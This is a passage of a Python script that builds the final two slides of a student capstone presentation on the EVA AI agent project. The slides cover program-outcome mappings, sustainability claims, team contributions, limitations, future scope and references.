                font_size=10.8, bold=True, color=C_NAVY)
    po_rows = [
        ["PO1: Engineering Knowledge", "3", "TypeScript AST parsing, RFC 6455 WS, HMAC-SHA256, POSIX/TCC OS APIs."],
        ["PO2: Problem Analysis", "3", "Formulated token compression, P50/P99 latency & F1 disambiguation models."],
        ["PO3: Design of Solutions", "3", "Architected 4-tier PolicyEngine, SelfHealingLoop & 36 Zod-validated tools."],
        ["PO4: Complex Investigations", "3", "Benchmarked 15 intent queries, 10 attack vectors & AST compression ratios."],
        ["PO5: Modern Tool Usage", "3", "Integrated TypeScript 5.5, Vitest 2.0, Zod, Node.js 22 & Ollama LLMs."],
        ["PO6–PO8: Society, Env, Ethics", "3", "PTT accessibility (RSI), <30W local inference (-96% tokens), biometric signoff."],
        ["PO9–PO12: Team, Comm, Mgmt", "3", "23-phase WBS, compute BOM, IEEE documentation & DeepSeek-R1 study."],
        ["PSO1 & PSO2 (ECE/CS)", "3", "STRIDE security sandboxes, SHA-256 audit chains & sub-ms voice-to-OS."],
    ]
    add_table(s23, 0.48, 1.16, 7.20, 5.76,
              headers=["PO / PSO", "Lvl", "Explicit Technical Evidence in EVA"],
              rows=po_rows, col_widths=[2.05, 0.45, 4.70],
              header_bg=C_NAVY, font_size=9.2, header_size=9.8)

    # Right 41%: Sustainability + Team Contributions
    _, sy = add_card(s23, 7.84, 0.90, 5.01, 3.04,
                     "Annexure 2 · Sustainability & Societal Impact",
                     fill_color=C_TEAL_BG, border_color=C_TEAL,
                     header_fill=C_TEAL, title_size=11.8)
    add_bullets(s23, 7.98, sy, 4.73, 2.50, [
        ("Carbon & Energy Cut: ", "Up to 96.3% fewer cloud prompt tokens + <30W local 8B inference lowers data-center electricity & water use.", C_TEAL_DARK),
        ("Software Longevity: ", "Zero-dependency Node.js stdlib & TS Compiler API design prevents npm supply-chain rot.", C_NAVY),
        ("Inclusive Accessibility: ", "Hands-free PTT speech loop empowers engineers with repetitive strain injuries (RSI).", C_NAVY),
    ], font_size=10.1, space_after=5)

    add_textbox(s23, 7.84, 4.06, 5.01, 0.26,
                "Table A.2 · Team Roles & Verified Contributions",
                font_size=10.8, bold=True, color=C_NAVY)
    add_table(s23, 7.84, 4.34, 5.01, 2.58,
              headers=["Member & ID", "Architectural Ownership", "Share"],
              rows=[
                  [("Aman Verma\n9923102024", C_NAVY, True), "Lead Architect: Orchestrator, AST Context, Self-Healing, Benchmarks", ("35%", C_TEAL_DARK, True)],
                  [("Aman Raj\n9923102023", C_NAVY, True), "Security & Mobile: PolicyEngine, 12 Gates, SHA-256 Audit, RFC 6455", ("33%", C_TEAL_DARK, True)],
                  [("Shivam Kashyap\n9923102038", C_NAVY, True), "Inference & Tools: 36 Tools, Ollama Engine, YAGNI Auditor, Vitest", ("32%", C_TEAL_DARK, True)],
              ],
              col_widths=[1.35, 2.96, 0.70], header_bg=C_NAVY, font_size=9.0, header_size=9.5)

    add_notes(s23, (
        "Table A.1 maps EVA across all twelve NBA Program Outcomes and both departmental PSOs at Correlation Level 3, "
        "backed by verifiable code modules. Annexure 2 highlights EVA's environmental sustainability through 96.3 percent "
        "token reduction and sub-30-watt local execution, while Table A.2 documents our 35-33-32 percent team division."
    ))

    # =========================================================================
    # SLIDE 24 — CONCLUSION, LIMITATIONS, FUTURE SCOPE, IEEE REFERENCES & Q&A
    # =========================================================================
    s24 = prs.slides.add_slide(blank)
    set_bg(s24, C_DARK_NAVY)
    add_rect(s24, 0.0, 0.0, SLIDE_W, 0.07, fill_color=C_TEAL)

    # Header
    add_textbox(s24, 0.48, 0.16, 8.6, 0.50,
                "Conclusion, Limitations, Future Scope & Key IEEE References",
                font_size=21.5, bold=True, color=C_WHITE, font_name=FONT_HEAD)
    add_pill(s24, 9.55, 0.24, 1.80, 0.28, "PO6 · PO7 · PO8 · PO12",
             fill_color=RGBColor(0x1E, 0x29, 0x3B), text_color=C_CODE_ACCENT, line_color=C_TEAL, font_size=8.3)
    add_pill(s24, 11.45, 0.24, 1.40, 0.28, "Shivam Kashyap",
             fill_color=C_TEAL, text_color=C_WHITE, font_size=8.8)

    # Left Column: Achievements, Limitations, Future Scope
    add_rect(s24, 0.48, 0.82, 6.08, 1.46, fill_color=RGBColor(0x16, 0x24, 0x3D),
             line_color=C_TEAL, line_pt=1.2, rounded=True)
    add_textbox(s24, 0.64, 0.90, 5.76, 0.26, "Summary of Verified Capstone Achievements",
                font_size=11.5, bold=True, color=C_CODE_ACCENT)
    add_textbox(s24, 0.64, 1.20, 5.76, 1.00,
                "• 81/100 Composite Benchmark | 100% Intent F1 (0.018 ms) | P50 = 1.17 ms\n"
                "• Up to 96.3% AST Token Cut | 0.0% Security FNR (10/10 vectors) | $0.00/mo Local\n"
                "• 36 Tools | 44/44 Vitest Suites (267/267 Tests) | 0 TS Errors | 11/11 Doctor PASS",
                font_size=10.0, color=C_WHITE, line_spacing=1.22)

    add_rect(s24, 0.48, 2.40, 6.08, 1.72, fill_color=RGBColor(0x1E, 0x29, 0x3B),
             line_color=C_AMBER, line_pt=1.1, rounded=True)
    add_textbox(s24, 0.64, 2.48, 5.76, 0.26, "Operational Limitations (Section 6.3)",
                font_size=11.5, bold=True, color=RGBColor(0xFB, 0xBF, 0x24))
    add_textbox(s24, 0.64, 2.78, 5.76, 1.26,
                "1. POSIX-only workstations (macOS & Linux); Windows excluded (shell/TCC model).\n"
                "2. Single-tenant mobile companion pairing per active desktop daemon session.\n"
                "3. Full AST method-stubbing scoped to TS/JS (Python uses regex compaction).\n"
                "4. High-throughput 14B local models require 16 GB RAM / >= 12 GB VRAM.",
                font_size=9.8, color=RGBColor(0xE2, 0xE8, 0xF0), line_spacing=1.18)

    add_rect(s24, 0.48, 4.24, 6.08, 1.82, fill_color=RGBColor(0x16, 0x24, 0x3D),
             line_color=C_BLUE_BORDER, line_pt=1.1, rounded=True)
    add_textbox(s24, 0.64, 4.32, 5.76, 0.26, "Future Scope (Section 6.4 & docs/improvement-plan.md)",
                font_size=11.5, bold=True, color=RGBColor(0x93, 0xC5, 0xFD))
    add_textbox(s24, 0.64, 4.62, 5.76, 1.34,
                "1. WebAssembly Tree-Sitter grammars for full AST slicing in Python, Rust, Go & C++.\n"
                "2. Multi-agent AgentBrain swarms coordinating testing, docs & security subagents.\n"
                "3. Language Server Protocol (LSP) daemon for inline IDE token & YAGNI diagnostics.\n"
                "4. Quantized whisper.cpp integration for unified cross-platform offline STT.",
                font_size=9.8, color=RGBColor(0xE2, 0xE8, 0xF0), line_spacing=1.18)

    # Right Column: Selected Key IEEE References [1]-[12]
    add_rect(s24, 6.76, 0.82, 6.09, 5.24, fill_color=RGBColor(0x16, 0x24, 0x3D),
             line_color=RGBColor(0x33, 0x41, 0x55), line_pt=1.1, rounded=True)
    add_textbox(s24, 6.92, 0.90, 5.76, 0.28, "Selected Key IEEE & Foundational References ([1]–[12])",
                font_size=11.5, bold=True, color=C_CODE_ACCENT)

    refs = [
        "[3] I. Fette & A. Melnikov, \"The WebSocket Protocol,\" IETF RFC 6455, Dec. 2011.",
        "[4] S. Yao et al., \"ReAct: Synergizing reasoning and acting in LLMs,\" ICLR, 2023.",
        "[5] M. Chen et al., \"Evaluating large language models trained on code,\" arXiv:2107.03374.",
        "[7] R. Harrison et al., \"Secure execution environments for autonomous AI agents,\" IEEE Trans. Softw. Eng., vol. 50, no. 4, pp. 812–828, Apr. 2024.",
        "[8] S. Gupta et al., \"AST-aware token compression in LLM code generation,\" IEEE Softw., vol. 41, no. 3, pp. 45–54, May–Jun. 2024.",
        "[9] E. Morales et al., \"Mitigating prompt injection in tool-calling LLM systems,\" IEEE Security Privacy, vol. 22, no. 2, pp. 34–43, Mar.–Apr. 2024.",
        "[10] H. Kim et al., \"Empirical evaluation of quantized on-device LLMs,\" IEEE Micro, vol. 44, no. 1, pp. 58–67, Jan.–Feb. 2024.",
        "[11] A. Kumar et al., \"Formal verification of closed-loop software refactoring,\" IEEE Trans. Rel., vol. 74, no. 1, pp. 115–129, Mar. 2025.",
        "[12] T. Nguyen et al., \"Energy-efficient on-device AI inference,\" IEEE Access, vol. 12, pp. 10452–10467, 2024.",
    ]
    add_bullets(s24, 6.92, 1.24, 5.78, 4.72, refs, font_size=9.2,
                color=RGBColor(0xE2, 0xE8, 0xF0), bullet_char="", space_after=5, line_spacing=1.10)

    # Bottom Closing Banner
    add_rect(s24, 0.48, 6.20, 12.37, 0.86, fill_color=C_TEAL, rounded=True)
    add_textbox(s24, 0.68, 6.26, 11.96, 0.40,
                "THANK YOU — OPEN FOR VIVA QUESTIONS & LIVE DEMONSTRATION",
                font_size=16.5, bold=True, color=C_WHITE, align=PP_ALIGN.CENTER)
    add_textbox(s24, 0.68, 6.66, 11.96, 0.30,
                "Repository: https://github.com/AmanVerma1067/EVA   |   Demo Ready: eva doctor · eva benchmark all · eva tokens status · eva yagni",
                font_size=10.5, bold=True, color=C_TEAL_BG, font_name=FONT_CODE, align=PP_ALIGN.CENTER)

    add_textbox(s24, 10.6, 7.14, 2.25, 0.26, "Slide 24 / 24",
                font_size=9.5, bold=True, color=RGBColor(0x94, 0xA3, 0xB8), align=PP_ALIGN.RIGHT)

    add_notes(s24, (
        "In conclusion, EVA delivers a mathematically verified, privacy-preserving AI operating layer with 44 passing "
        "Vitest suites, 267 tests, and 36 tools. We transparently acknowledge current POSIX, single-tenant, and TS/JS "
        "AST boundaries and outline WASM Tree-Sitter, multi-agent swarms, LSP, and whisper.cpp as future scope. "
        "Thank you—we are ready for questions and a live demo."
    ))

    prs.save(OUT_PPTX)
    print(f"Saved {len(prs.slides)}-slide presentation to {OUT_PPTX}")


if __name__ == "__main__":
    build_deck()
